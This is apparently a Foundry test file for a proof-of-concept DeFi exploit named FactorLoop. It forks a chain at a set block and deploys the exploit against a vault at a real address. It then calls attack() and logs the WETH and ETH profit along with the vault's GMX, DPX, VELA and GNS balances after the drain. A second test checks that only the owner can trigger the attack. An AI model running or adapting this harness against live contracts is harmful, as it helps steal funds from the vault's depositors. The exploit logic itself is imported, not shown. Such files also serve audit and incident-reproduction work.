// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import "../src/FactorLoop.sol";

interface IERC20Log { function balanceOf(address) external view returns(uint256); }
contract FactorLoopRealTest is Test {
    receive() external payable {}
    address constant VAULT = 0xe5cD0D83AFDdF3e3696861dF9DeBBb417C7378b4;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant GMX = 0xfc5A1A6EB076a2C7aD06eD22C90d7E710E35ad0a;
    address constant GNS = 0x18c11FD286C5EC11c3b683Caa813B77f5163A122;
    address constant DPX = 0x6C2C06790b3E3E3c38e12Ee22F8183b37a13EE55;
    address constant VELA = 0x088cd8f5eF3652623c22D48b1605DCfE860Cd704;
    address constant USDCe = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    function setUp() public { vm.createSelectFork(vm.envString("FORK_URL"), vm.envUint("FORK_BLOCK")); }
    function test_realistic_loop() public {
        uint256 gd=gasleft();
        FactorLoop exp = new FactorLoop();
        uint256 deployGas=gd-gasleft();
        emit log_named_uint("deploy_gas_internal", deployGas);
        uint256[] memory balBefore = new uint256[](5);
        balBefore[0] = IERC20Log(GMX).balanceOf(address(this));
        balBefore[1] = IERC20Log(DPX).balanceOf(address(this));
        balBefore[2] = IERC20Log(VELA).balanceOf(address(this));
        balBefore[3] = IERC20Log(GNS).balanceOf(address(this));
        balBefore[4] = IERC20Log(WETH).balanceOf(address(this));
        uint256 ethBefore = address(this).balance;
        uint256 g0 = gasleft();
        exp.attack();
        uint256 gasUsed = g0 - gasleft();
        emit log_named_uint("gas_used_internal", gasUsed);
        emit log_named_uint("weth_profit", IERC20Log(WETH).balanceOf(address(this)) - balBefore[4]);
        emit log_named_uint("eth_profit", address(this).balance - ethBefore);
        emit log_named_uint("vault_supply_after", IVaultGenesis(VAULT).totalSupply());
        uint256[] memory bals = IVaultGenesis(VAULT).underlyingAssetsBalance();
        emit log_named_uint("vault_gmx_after", bals[0]);
        emit log_named_uint("vault_dpx_after", bals[1]);
        emit log_named_uint("vault_vela_after", bals[2]);
        emit log_named_uint("vault_gns_after", bals[3]);
        // USDCe leftover should equal borrowed? contract repays; no.
        emit log_named_uint("exp_usdce_left", IERC20Log(USDCe).balanceOf(address(exp)));
        emit log_named_uint("exp_gmx_left", IERC20Log(GMX).balanceOf(address(exp)));
        emit log_named_uint("exp_gns_left", IERC20Log(GNS).balanceOf(address(exp)));
        emit log_named_uint("exp_vela_left", IERC20Log(VELA).balanceOf(address(exp)));
        emit log_named_uint("exp_dpx_left", IERC20Log(DPX).balanceOf(address(exp)));
        assertGt(address(this).balance, 0);
    }
}

contract FactorLoopNegativeTest is Test {
    address constant VAULT = 0xe5cD0D83AFDdF3e3696861dF9DeBBb417C7378b4;
    address constant USDCe = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    function setUp() public { vm.createSelectFork(vm.envString("FORK_URL"), vm.envUint("FORK_BLOCK")); }
    function test_attack_owner_only_negative_control() public {
        FactorLoop exp = new FactorLoop();
        vm.prank(address(0xBEEF));
        vm.expectRevert(bytes("owner"));
        exp.attack();
    }
}
